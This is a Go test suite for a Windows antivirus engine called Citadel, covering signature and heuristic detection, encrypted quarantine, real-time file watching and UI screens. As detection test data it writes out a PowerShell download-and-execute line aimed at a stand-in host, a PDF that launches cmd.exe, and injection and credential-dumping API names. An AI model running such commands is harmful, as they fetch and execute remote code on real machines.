package main

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

func testAVEngine(t *testing.T) *AVEngine {
	t.Helper()
	t.Setenv("LOCALAPPDATA", t.TempDir())
	engine, err := OpenAVEngine()
	if err != nil {
		t.Fatalf("OpenAVEngine: %v", err)
	}
	return engine
}

func installAVPattern(t *testing.T, engine *AVEngine) {
	t.Helper()
	set := &AVSignatures{
		Version: "test-1",
		Updated: time.Now().UTC(),
		Hashes:  map[string]string{},
		Patterns: []AVPattern{{
			Name:     "Citadel.Test.Marker",
			Bytes:    []byte("CITADEL-TEST-MARKER"),
			MaxBytes: 4096,
		}},
	}
	if err := SaveAVSignatures(engine.SignaturePath, set); err != nil {
		t.Fatalf("SaveAVSignatures: %v", err)
	}
	if err := engine.ReloadSignatures(); err != nil {
		t.Fatalf("ReloadSignatures: %v", err)
	}
}

func TestAVDefaultSignaturesMatchEICARInMemory(t *testing.T) {
	set := defaultAVSignatures()
	if name, ok := set.matchHash(avEicarHash); !ok || name != "EICAR-Test-File" {
		t.Fatalf("default hash signature did not match: %q %v", name, ok)
	}
	if name, ok := set.matchPattern([]byte("prefix " + eicarString + " suffix")); !ok || !strings.Contains(name, "EICAR") {
		t.Fatalf("default byte pattern did not match: %q %v", name, ok)
	}
}

func TestAVScanFindsPatternAndLeavesFile(t *testing.T) {
	engine := testAVEngine(t)
	installAVPattern(t, engine)
	root := t.TempDir()
	path := filepath.Join(root, "sample.txt")
	content := []byte("hello CITADEL-TEST-MARKER world")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatal(err)
	}
	report, err := engine.Scan(context.Background(), "custom", root, nil)
	if err != nil {
		t.Fatalf("Scan: %v", err)
	}
	if report.Scanned != 1 {
		t.Fatalf("scanned = %d, want 1", report.Scanned)
	}
	if len(report.Detections) != 1 {
		t.Fatalf("detections = %d, want 1", len(report.Detections))
	}
	det := report.Detections[0]
	if det.Kind != "pattern" || det.Name != "Citadel.Test.Marker" {
		t.Fatalf("detection = %+v", det)
	}
	if det.SHA256 != hashString(content) {
		t.Fatalf("detection hash = %q, want %q", det.SHA256, hashString(content))
	}
	if _, err := os.Stat(path); err != nil {
		t.Fatalf("scan removed the file: %v", err)
	}
	if recent := engine.RecentDetections(10); len(recent) != 1 {
		t.Fatalf("recent detections = %d, want 1", len(recent))
	}
	data, err := os.ReadFile(engine.LogPath)
	if err != nil || !bytes.Contains(data, []byte("Citadel.Test.Marker")) {
		t.Fatalf("detection log missing entry: %v %q", err, data)
	}
}

func TestAVScanUsesHashSignature(t *testing.T) {
	engine := testAVEngine(t)
	root := t.TempDir()
	content := []byte("hash-signature test")
	path := filepath.Join(root, "hash.bin")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatal(err)
	}
	set := &AVSignatures{
		Version: "hash-test",
		Updated: time.Now().UTC(),
		Hashes:  map[string]string{hashString(content): "Citadel.Test.Hash"},
	}
	if err := SaveAVSignatures(engine.SignaturePath, set); err != nil {
		t.Fatal(err)
	}
	if err := engine.ReloadSignatures(); err != nil {
		t.Fatal(err)
	}
	report, err := engine.Scan(context.Background(), "custom", path, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(report.Detections) != 1 || report.Detections[0].Kind != "hash" {
		t.Fatalf("detections = %+v", report.Detections)
	}
}

func TestAVScanHonorsExclusions(t *testing.T) {
	engine := testAVEngine(t)
	installAVPattern(t, engine)
	root := t.TempDir()
	allowed := filepath.Join(root, "allowed.txt")
	excluded := filepath.Join(root, "excluded.txt")
	if err := os.WriteFile(allowed, []byte("clean"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(excluded, []byte("CITADEL-TEST-MARKER"), 0o600); err != nil {
		t.Fatal(err)
	}
	engine.Config.Exclusions = append(engine.Config.Exclusions, excluded)
	report, err := engine.Scan(context.Background(), "custom", root, nil)
	if err != nil {
		t.Fatal(err)
	}
	if report.Scanned != 1 || len(report.Detections) != 0 {
		t.Fatalf("report = %+v", report)
	}
}

func TestAVExclusionGlobCrossesSeparators(t *testing.T) {
	engine := testAVEngine(t)
	engine.Config.Exclusions = []string{`*\Windows\WinSxS\*`, `*\node_modules\*`}
	for _, path := range []string{
		`C:\Windows\WinSxS\amd64_deep\file.dll`,
		`D:\projects\app\node_modules\pkg\index.js`,
	} {
		if !engine.isExcluded(path) {
			t.Fatalf("%s was not excluded", path)
		}
	}
	if engine.isExcluded(`C:\Windows\System32\kernel32.dll`) {
		t.Fatal("unrelated system file was excluded")
	}
	if !avGlobMatch(`a?c*`, `abcdef`) {
		t.Fatal("glob with ? and * did not match")
	}
}

func TestAVQuarantineRoundTrip(t *testing.T) {
	engine := testAVEngine(t)
	path := filepath.Join(t.TempDir(), "suspect.bin")
	content := []byte("quarantine me")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatal(err)
	}
	det := AVIDetection{Path: path, SHA256: hashString(content), Name: "Test.Threat", Kind: "hash"}
	entry, err := engine.Quarantine.Add(path, det, true)
	if err != nil {
		t.Fatalf("Add: %v", err)
	}
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("original still exists after quarantine: %v", err)
	}
	entries, err := engine.Quarantine.List()
	if err != nil || len(entries) != 1 {
		t.Fatalf("List = %+v, %v", entries, err)
	}
	blob, err := os.ReadFile(filepath.Join(engine.Quarantine.Dir, entry.ID+".q"))
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(blob, content) {
		t.Fatal("quarantine blob contains plaintext")
	}
	restored, err := engine.Quarantine.Restore(entry.ID)
	if err != nil {
		t.Fatalf("Restore: %v", err)
	}
	if restored != path {
		t.Fatalf("restored path = %q, want %q", restored, path)
	}
	got, err := os.ReadFile(path)
	if err != nil || !bytes.Equal(got, content) {
		t.Fatalf("restored content = %q, %v", got, err)
	}
	if _, err := engine.Quarantine.Restore(entry.ID); err == nil {
		t.Fatal("second restore should fail because the entry is gone")
	}
	if err := engine.Quarantine.Delete(entry.ID); err == nil {
		t.Fatal("delete of a missing entry should fail")
	}
}

func TestAVQuarantineRefusesHashMismatchAndOverwrite(t *testing.T) {
	engine := testAVEngine(t)
	path := filepath.Join(t.TempDir(), "suspect.bin")
	content := []byte("original")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatal(err)
	}
	det := AVIDetection{Path: path, SHA256: strings.Repeat("0", 64)}
	if _, err := engine.Quarantine.Add(path, det, true); err == nil {
		t.Fatal("hash mismatch should fail")
	}
	if data, err := os.ReadFile(path); err != nil || !bytes.Equal(data, content) {
		t.Fatalf("original changed after failed Add: %q %v", data, err)
	}

	det.SHA256 = hashString(content)
	entry, err := engine.Quarantine.Add(path, det, true)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte("new file"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := engine.Quarantine.Restore(entry.ID); err == nil || !strings.Contains(err.Error(), "overwrite") {
		t.Fatalf("Restore over existing file error = %v", err)
	}
	if data, err := os.ReadFile(path); err != nil || string(data) != "new file" {
		t.Fatalf("existing file was overwritten: %q %v", data, err)
	}
	if err := engine.Quarantine.Delete(entry.ID); err != nil {
		t.Fatal(err)
	}
	if engine.Quarantine.Count() != 0 {
		t.Fatal("delete left metadata behind")
	}
}

func TestAVQuarantineRejectsTraversalIDs(t *testing.T) {
	engine := testAVEngine(t)
	for _, id := range []string{"../escape", `..\escape`, "a/b", ""} {
		if _, err := engine.Quarantine.Get(id); err == nil {
			t.Errorf("Get(%q) accepted an unsafe id", id)
		}
		if err := engine.Quarantine.Delete(id); err == nil {
			t.Errorf("Delete(%q) accepted an unsafe id", id)
		}
	}
}

func TestAVSignatureValidation(t *testing.T) {
	dir := t.TempDir()
	valid := filepath.Join(dir, "valid.json")
	if err := os.WriteFile(valid, []byte(`{
		"version": "test",
		"updated": "2026-01-02T03:04:05Z",
		"hashes": {"`+strings.Repeat("a", 64)+`": "Test.Hash"},
		"patterns": [{"name":"Test.Pattern","hex":"414243","max_bytes":999999999}]
	}`), 0o600); err != nil {
		t.Fatal(err)
	}
	set, err := LoadAVSignatures(valid)
	if err != nil {
		t.Fatalf("LoadAVSignatures: %v", err)
	}
	if hashes, patterns := set.counts(); hashes != 1 || patterns != 1 {
		t.Fatalf("counts = %d/%d", hashes, patterns)
	}
	if set.Patterns[0].MaxBytes != avMaxPatternWindow {
		t.Fatalf("window = %d, want clamp to %d", set.Patterns[0].MaxBytes, avMaxPatternWindow)
	}

	bad := []string{
		`{"version":"x","hashes":{"abc":"name"}}`,
		`{"version":"x","hashes":{"` + strings.Repeat("a", 64) + `":""}}`,
		`{"version":"x","patterns":[{"name":"p","hex":"zz"}]}`,
		`{"version":"x","hashes":{},"patterns":[]}`,
	}
	for i, text := range bad {
		path := filepath.Join(dir, "bad"+string(rune('a'+i))+".json")
		if err := os.WriteFile(path, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
		if _, err := LoadAVSignatures(path); err == nil {
			t.Errorf("invalid signature set %d was accepted", i)
		}
	}
}

func TestAVPEHeuristics(t *testing.T) {
	if score, reasons := analyzePE([]byte("MZ"), false); score != 0 || len(reasons) != 0 {
		t.Fatalf("short data = %d, %v", score, reasons)
	}
	truncated := make([]byte, 0x50)
	copy(truncated, "MZ")
	binary.LittleEndian.PutUint32(truncated[0x3c:], 0x40)
	if score, reasons := analyzePE(truncated, false); score == 0 || len(reasons) == 0 {
		t.Fatalf("truncated header = %d, %v", score, reasons)
	}

	image := syntheticPE("UPX0", 0xE0000020)
	score, reasons := analyzePE(image, false)
	if score < 50 || len(reasons) < 2 {
		t.Fatalf("synthetic packed PE = %d, %v", score, reasons)
	}
	// A large file is only sampled; out-of-window sections must not be treated
	// as corrupt or high-entropy.
	late := syntheticPE(".text", 0xE0000020)
	binary.LittleEndian.PutUint32(late[0x138+16:], 0x1000)
	if score, reasons := analyzePE(late, false); score < 60 || len(reasons) < 2 {
		t.Fatalf("out-of-file section = %d, %v", score, reasons)
	}
	if score, reasons := analyzePE(late, true); score != 30 || len(reasons) != 1 {
		t.Fatalf("truncated-window PE was over-scored = %d, %v", score, reasons)
	}

	engine := testAVEngine(t)
	engine.Config.HeuristicScore = 50
	path := filepath.Join(t.TempDir(), "packed.exe")
	if err := os.WriteFile(path, image, 0o600); err != nil {
		t.Fatal(err)
	}
	report, err := engine.Scan(context.Background(), "custom", path, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(report.Detections) != 1 || report.Detections[0].Kind != "heuristic" {
		t.Fatalf("detections = %+v", report.Detections)
	}
}

func syntheticPE(sectionName string, characteristics uint32) []byte {
	data := make([]byte, 0x400)
	copy(data, "MZ")
	binary.LittleEndian.PutUint32(data[0x3c:], 0x40)
	copy(data[0x40:], "PE\x00\x00")
	coff := 0x44
	binary.LittleEndian.PutUint16(data[coff+2:], 1)
	binary.LittleEndian.PutUint16(data[coff+16:], 0xE0)
	opt := coff + 20
	binary.LittleEndian.PutUint16(data[opt:], 0x10b)
	binary.LittleEndian.PutUint32(data[opt+16:], 0x1000)
	section := opt + 0xE0
	copy(data[section:section+8], sectionName)
	binary.LittleEndian.PutUint32(data[section+8:], 0x200)
	binary.LittleEndian.PutUint32(data[section+12:], 0x1000)
	binary.LittleEndian.PutUint32(data[section+16:], 0x200)
	binary.LittleEndian.PutUint32(data[section+20:], 0x200)
	binary.LittleEndian.PutUint32(data[section+36:], characteristics)
	return data
}

func TestAVPEImportHeuristics(t *testing.T) {
	if score, reasons := importHeuristicReasons([]string{"CreateFileW", "ReadFile", "MessageBoxW"}); score != 0 || len(reasons) != 0 {
		t.Fatalf("benign imports = %d, %v", score, reasons)
	}
	score, reasons := importHeuristicReasons([]string{
		"KERNEL32.dll!VirtualAlloc",
		"KERNEL32.dll!VirtualProtect",
		"KERNEL32.dll!WriteProcessMemory",
		"KERNEL32.dll!CreateRemoteThread",
		"KERNEL32.dll!IsDebuggerPresent",
		"KERNEL32.dll!NtQueryInformationProcess",
	})
	if score < 50 || len(reasons) < 2 {
		t.Fatalf("injection imports = %d, %v", score, reasons)
	}
	if score, reasons := importHeuristicReasons([]string{"KERNEL32.dll!OpenProcess"}); score != 0 || len(reasons) != 0 {
		t.Fatalf("single injection API was over-weighted = %d, %v", score, reasons)
	}
	if score, reasons := importHeuristicReasons([]string{"KERNEL32.dll!MiniDumpWriteDump"}); score != 40 || len(reasons) != 1 {
		t.Fatalf("credential import = %d, %v", score, reasons)
	}
}

func TestAVScanFindsScriptHeuristic(t *testing.T) {
	engine := testAVEngine(t)
	root := t.TempDir()
	path := filepath.Join(root, "dropper.ps1")
	content := []byte("IEX (New-Object Net.WebClient).DownloadString('http://invalid.example/x'); powershell -enc AAAA")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatal(err)
	}
	report, err := engine.Scan(context.Background(), "custom", path, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(report.Detections) != 1 {
		t.Fatalf("detections = %+v", report.Detections)
	}
	det := report.Detections[0]
	if det.Kind != "script" || det.Category != "script" || det.Severity == "" {
		t.Fatalf("detection metadata = %+v", det)
	}
	if !strings.Contains(det.Name, "PowerShell") || !strings.Contains(det.Reason, "encoded") {
		t.Fatalf("detection content = %+v", det)
	}
}

func TestAVScanClassifiesPDFDocument(t *testing.T) {
	engine := testAVEngine(t)
	path := filepath.Join(t.TempDir(), "invoice.pdf")
	pdf := []byte(`%PDF-1.7
1 0 obj << /Type /Catalog /OpenAction 4 0 R >> endobj
4 0 obj << /S /JavaScript /JS (app.alert('x');) >> endobj
5 0 obj << /S /Launch /F (cmd.exe) >> endobj
%%EOF`)
	if err := os.WriteFile(path, pdf, 0o600); err != nil {
		t.Fatal(err)
	}
	report, err := engine.Scan(context.Background(), "custom", path, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(report.Detections) != 1 {
		t.Fatalf("detections = %+v", report.Detections)
	}
	det := report.Detections[0]
	if det.Kind != "pdf" || det.Category != "document" || det.Name != "Suspicious PDF" {
		t.Fatalf("pdf detection = %+v", det)
	}
	if det.Severity != "medium" && det.Severity != "high" {
		t.Fatalf("severity = %q", det.Severity)
	}
}

func TestAVArchiveScanFindsSignatureInZip(t *testing.T) {
	engine := testAVEngine(t)
	memberContent := []byte("prefix " + eicarString + " suffix")
	set := &AVSignatures{
		Version: "archive-test",
		Updated: time.Now().UTC(),
		Hashes:  map[string]string{hashString(memberContent): "Citadel.Test.Archive"},
	}
	if err := SaveAVSignatures(engine.SignaturePath, set); err != nil {
		t.Fatal(err)
	}
	if err := engine.ReloadSignatures(); err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(t.TempDir(), "delivery.zip")
	f, err := os.Create(path)
	if err != nil {
		t.Fatal(err)
	}
	zw := zip.NewWriter(f)
	member, err := zw.Create("readme.txt")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := member.Write(memberContent); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}

	report, err := engine.Scan(context.Background(), "custom", path, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(report.Detections) != 1 {
		t.Fatalf("detections = %+v", report.Detections)
	}
	det := report.Detections[0]
	if det.Path != path || det.Kind != "archive" || !strings.HasPrefix(det.Name, "Archive: ") {
		t.Fatalf("archive detection = %+v", det)
	}
	if !strings.Contains(det.Reason, "readme.txt") || !strings.Contains(det.Name, "Citadel.Test.Archive") {
		t.Fatalf("archive reason/name = %+v", det)
	}
	if det.Category != "malware" || det.Severity != "high" {
		t.Fatalf("archive classification = %+v", det)
	}
}

func TestAVScanFindsPEImportCluster(t *testing.T) {
	engine := testAVEngine(t)
	engine.Config.HeuristicScore = 50
	path := filepath.Join(t.TempDir(), "inject.exe")
	if err := os.WriteFile(path, syntheticPEWithImports(), 0o600); err != nil {
		t.Fatal(err)
	}
	report, err := engine.Scan(context.Background(), "custom", path, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(report.Detections) != 1 || report.Detections[0].Kind != "heuristic" {
		t.Fatalf("detections = %+v", report.Detections)
	}
	if !strings.Contains(report.Detections[0].Reason, "process-injection") {
		t.Fatalf("import cluster reason missing: %q", report.Detections[0].Reason)
	}
}

func syntheticPEWithImports() []byte {
	data := syntheticPE(".text", 0xE0000020)
	data = append(data, make([]byte, 0x1000-len(data))...)
	coff := 0x44
	opt := coff + 20
	binary.LittleEndian.PutUint32(data[opt+92:], 16)      // NumberOfRvaAndSizes
	binary.LittleEndian.PutUint32(data[opt+104:], 0x1000) // import directory RVA
	binary.LittleEndian.PutUint32(data[opt+108:], 0x100)  // import directory size
	section := opt + 0xE0
	binary.LittleEndian.PutUint32(data[section+8:], 0x800)  // virtual size
	binary.LittleEndian.PutUint32(data[section+16:], 0x800) // raw size
	// Import descriptor at raw 0x200 / RVA 0x1000.
	binary.LittleEndian.PutUint32(data[0x200:], 0x1040) // OriginalFirstThunk
	binary.LittleEndian.PutUint32(data[0x20c:], 0x1140) // Name
	binary.LittleEndian.PutUint32(data[0x210:], 0x1040) // FirstThunk
	// Thunk array at raw 0x240 / RVA 0x1040.
	for i, rva := range []uint32{0x1060, 0x1090, 0x10c0, 0} {
		binary.LittleEndian.PutUint32(data[0x240+i*4:], rva)
	}
	for _, item := range []struct {
		off  int
		name string
	}{
		{0x260, "VirtualAlloc"},
		{0x290, "WriteProcessMemory"},
		{0x2c0, "CreateRemoteThread"},
	} {
		copy(data[item.off+2:], item.name+"\x00")
	}
	copy(data[0x340:], "KERNEL32.dll\x00")
	return data
}

func TestAVRealtimeRunDetectsNotification(t *testing.T) {
	if testing.Short() {
		t.Skip("notification timing test")
	}
	engine := testAVEngine(t)
	installAVPattern(t, engine)
	root := t.TempDir()
	watcher := NewAVRealtime(engine, []string{root}, 2*time.Second)
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	dets := make(chan AVIDetection, 4)
	go watcher.Run(ctx, func(det AVIDetection) {
		select {
		case dets <- det:
		default:
		}
	})
	time.Sleep(300 * time.Millisecond)
	path := filepath.Join(root, "dropped.txt")
	if err := os.WriteFile(path, []byte("CITADEL-TEST-MARKER"), 0o600); err != nil {
		t.Fatal(err)
	}
	select {
	case det := <-dets:
		if det.Path != path {
			t.Fatalf("detection path = %q, want %q", det.Path, path)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("real-time watcher did not report a new file")
	}
}

func TestAVRealtimeDetectsNewAndChangedFiles(t *testing.T) {
	engine := testAVEngine(t)
	installAVPattern(t, engine)
	root := t.TempDir()
	watcher := NewAVRealtime(engine, []string{root}, 2*time.Second)
	ctx := context.Background()
	watcher.baseline(ctx)

	path := filepath.Join(root, "new.txt")
	if err := os.WriteFile(path, []byte("CITADEL-TEST-MARKER"), 0o600); err != nil {
		t.Fatal(err)
	}
	var got []AVIDetection
	watcher.poll(ctx, func(det AVIDetection) { got = append(got, det) })
	if len(got) != 1 {
		t.Fatalf("new file detections = %d, want 1", len(got))
	}
	watcher.poll(ctx, func(det AVIDetection) { got = append(got, det) })
	if len(got) != 1 {
		t.Fatalf("unchanged poll produced another detection: %d", len(got))
	}
	watcher.scanPath(ctx, path, func(det AVIDetection) { got = append(got, det) }, true)
	watcher.scanPath(ctx, path, func(det AVIDetection) { got = append(got, det) }, true)
	if len(got) != 1 {
		t.Fatalf("forced rescan duplicated an unchanged detection: %d", len(got))
	}
	if err := os.WriteFile(path, []byte("CITADEL-TEST-MARKER changed"), 0o600); err != nil {
		t.Fatal(err)
	}
	watcher.poll(ctx, func(det AVIDetection) { got = append(got, det) })
	if len(got) != 2 {
		t.Fatalf("changed file detections = %d, want 2", len(got))
	}
}

func TestAVScanCancellationReturns(t *testing.T) {
	engine := testAVEngine(t)
	root := t.TempDir()
	for i := 0; i < 20; i++ {
		if err := os.WriteFile(filepath.Join(root, fmt.Sprintf("f%02d.txt", i)), []byte("data"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	report, err := engine.Scan(ctx, "custom", root, nil)
	if err != nil {
		t.Fatal(err)
	}
	if !report.Cancelled {
		t.Fatalf("pre-cancelled scan did not report cancellation: %+v", report)
	}
}

func TestAVQuarantineMetadataTamperFailsClosed(t *testing.T) {
	engine := testAVEngine(t)
	path := filepath.Join(t.TempDir(), "suspect.bin")
	content := []byte("tamper test")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatal(err)
	}
	engine.Config.MaxFileMB = 1 << 60
	entry, err := engine.Quarantine.Add(path, AVIDetection{SHA256: hashString(content)}, false)
	if err != nil {
		t.Fatal(err)
	}
	_, metaPath := engine.Quarantine.entryPaths(entry.ID)
	data, err := os.ReadFile(metaPath)
	if err != nil {
		t.Fatal(err)
	}
	var tampered AVQuarantineEntry
	if err := json.Unmarshal(data, &tampered); err != nil {
		t.Fatal(err)
	}
	tampered.Original = filepath.Join(t.TempDir(), "redirected.bin")
	newMeta, err := json.Marshal(tampered)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(metaPath, newMeta, 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := engine.Quarantine.Restore(entry.ID); err == nil {
		t.Fatal("tampered metadata was accepted")
	}
	if _, err := os.Stat(tampered.Original); !os.IsNotExist(err) {
		t.Fatalf("tampered restore path was written: %v", err)
	}
}

func TestAVQuarantineKeyCreationIsRaceSafe(t *testing.T) {
	q, err := OpenAVQuarantine(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(q.KeyPath); err != nil {
		t.Fatal(err)
	}
	const workers = 16
	keys := make([][]byte, workers)
	errs := make(chan error, workers)
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			key, err := q.key()
			keys[i] = key
			if err != nil {
				errs <- err
			}
		}(i)
	}
	wg.Wait()
	close(errs)
	for err := range errs {
		t.Fatal(err)
	}
	for i := 1; i < workers; i++ {
		if !bytes.Equal(keys[0], keys[i]) {
			t.Fatalf("worker %d saw a different quarantine key", i)
		}
	}
	if len(keys[0]) != 32 {
		t.Fatalf("key length = %d", len(keys[0]))
	}
}

func TestAVScannerClampsHugeMaxFileSetting(t *testing.T) {
	engine := testAVEngine(t)
	engine.Config.MaxFileMB = 1 << 60
	path := filepath.Join(t.TempDir(), "small.txt")
	if err := os.WriteFile(path, []byte("small"), 0o600); err != nil {
		t.Fatal(err)
	}
	report, err := engine.Scan(context.Background(), "custom", path, nil)
	if err != nil {
		t.Fatal(err)
	}
	if report.Scanned != 1 {
		t.Fatalf("scanned = %d, want 1", report.Scanned)
	}
}

func TestAVDetectionQuarantineAction(t *testing.T) {
	engine := testAVEngine(t)
	dir := t.TempDir()
	path := filepath.Join(dir, "suspicious.ps1")
	if err := os.WriteFile(path, []byte("Invoke-Expression ([Convert]::FromBase64String('AAAA'))"), 0644); err != nil {
		t.Fatal(err)
	}
	hash, err := hashFile(path)
	if err != nil {
		t.Fatal(err)
	}
	engine.logDetection(AVIDetection{
		Time:   time.Now().UTC(),
		Path:   path,
		Name:   "Suspicious PowerShell",
		Kind:   "script",
		SHA256: hash,
		Reason: "encoded command",
	})
	a := NewApp()
	a.av = engine
	a.state = stAV
	a.avScreen = avViewDetections
	a.avSel = 0
	a.handleAVKey(Key{Ch: 'q'}, 10)
	if !strings.Contains(a.avNotice, "Press Q again") {
		t.Fatalf("first Q notice = %q", a.avNotice)
	}
	a.handleAVKey(Key{Ch: 'q'}, 10.5)
	if engine.Quarantine.Count() != 1 {
		t.Fatalf("quarantine count = %d, want 1", engine.Quarantine.Count())
	}
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("source still present: %v", err)
	}
}

func TestAVDetectionListScrollsToSelection(t *testing.T) {
	engine := testAVEngine(t)
	base := time.Now().UTC()
	for i := 0; i < 12; i++ {
		engine.logDetection(AVIDetection{
			Time: base.Add(time.Duration(-i) * time.Minute),
			Path: filepath.Join(t.TempDir(), fmt.Sprintf("threat-%02d.bin", i)),
			Name: fmt.Sprintf("Threat-%02d", i),
			Kind: "test",
		})
	}
	a := NewApp()
	a.av = engine
	a.state = stAV
	a.avScreen = avViewDetections
	a.avSel = 11
	a.buildAV(11)
	var b strings.Builder
	for r := rowContent; r < rowContent+rowCount; r++ {
		for c := 0; c < screenW; c++ {
			ch := a.grid[r][c]
			if ch == 0 {
				ch = ' '
			}
			b.WriteRune(ch)
		}
		b.WriteByte('\n')
	}
	out := b.String()
	if !strings.Contains(out, "> ") || !strings.Contains(out, "Threat-11") {
		t.Fatalf("selected detection is not visible:\n%s", out)
	}
}

func TestAVQuarantineRestoreNeedsConfirmation(t *testing.T) {
	engine := testAVEngine(t)
	path := filepath.Join(t.TempDir(), "suspect.bin")
	content := []byte("restore confirmation")
	if err := os.WriteFile(path, content, 0o600); err != nil {
		t.Fatal(err)
	}
	entry, err := engine.Quarantine.Add(path, AVIDetection{SHA256: hashString(content), Name: "Test"}, true)
	if err != nil {
		t.Fatal(err)
	}
	a := NewApp()
	a.av = engine
	a.state = stAV
	a.avScreen = avViewQuarantine
	a.avSel = 0
	a.handleAVKey(Key{Ch: 'r'}, 10)
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("first R restored the file without confirmation: %v", err)
	}
	a.handleAVKey(Key{Ch: 'r'}, 11)
	got, err := os.ReadFile(path)
	if err != nil || !bytes.Equal(got, content) {
		t.Fatalf("second R did not restore: %q %v", got, err)
	}
	if _, err := engine.Quarantine.Get(entry.ID); err == nil {
		t.Fatal("restored entry remains in quarantine")
	}
}

func TestAVRealtimeToggleAndStatusBar(t *testing.T) {
	engine := testAVEngine(t)
	engine.Config.RealtimePaths = []string{t.TempDir()}
	engine.Config.RealtimeIntervalSeconds = 2
	a := NewApp()
	a.av = engine
	a.toggleAVRealtime(11)
	if !a.avRealtimeOn() {
		t.Fatal("real-time watcher did not start")
	}
	a.drawStatusBar(11)
	if !gridContains(a, "AV WATCH") {
		t.Fatal("status bar does not show the real-time watcher")
	}
	a.toggleAVRealtime(11)
	if a.avRealtimeOn() {
		t.Fatal("real-time watcher did not stop")
	}
}

func TestAVOutputScreenLabelsCitadelEngine(t *testing.T) {
	a := &App{
		state:     stOut,
		outTitle:  "Citadel Antivirus - Quick Scan",
		outEngine: "Citadel Antivirus",
		out:       []outLine{{Text: "[OK] test", Kind: 7}},
		outDone:   true,
	}
	a.buildOutput(11)
	if !gridContains(a, "Engine: Citadel Antivirus") {
		t.Fatal("AV output does not label the Citadel engine")
	}
	if gridContains(a, "Windows Defender") {
		t.Fatal("AV output incorrectly labels Windows Defender")
	}
}

func TestAVCategoryAndScreens(t *testing.T) {
	t.Setenv("LOCALAPPDATA", t.TempDir())
	a := NewApp()
	a.isAdmin = true
	a.activate("go:av", 11)
	if a.menuPath != "av" {
		t.Fatalf("menuPath = %q, want av", a.menuPath)
	}
	a.activate("av:status", 11)
	if a.state != stAV || a.avScreen != avViewStatus {
		t.Fatalf("state = %v view = %v", a.state, a.avScreen)
	}
	a.buildAV(11)
	if !gridContains(a, "CITADEL ANTIVIRUS") {
		t.Fatal("status screen does not render its title")
	}
	a.handleAVKey(Key{Ch: 'c'}, 11)
	if a.avScreen != avViewConfig {
		t.Fatalf("config screen = %v", a.avScreen)
	}
	a.handleAVKey(Key{VK: 0x1B}, 11)
	if a.state != stMenu || a.menuPath != "av" {
		t.Fatalf("Esc state = %v path = %q", a.state, a.menuPath)
	}
	a.activate("av:signatures", 11)
	if a.avScreen != avViewSignatures {
		t.Fatalf("signature screen = %v", a.avScreen)
	}
	a.activate("av:detections", 11)
	if a.avScreen != avViewDetections {
		t.Fatalf("detections screen = %v", a.avScreen)
	}
}

func gridContains(a *App, want string) bool {
	for r := 0; r < screenH; r++ {
		var b strings.Builder
		for c := 0; c < screenW; c++ {
			ch := a.grid[r][c]
			if ch == 0 {
				ch = ' '
			}
			b.WriteRune(ch)
		}
		if strings.Contains(b.String(), want) {
			return true
		}
	}
	return false
}

func hashString(data []byte) string {
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:])
}
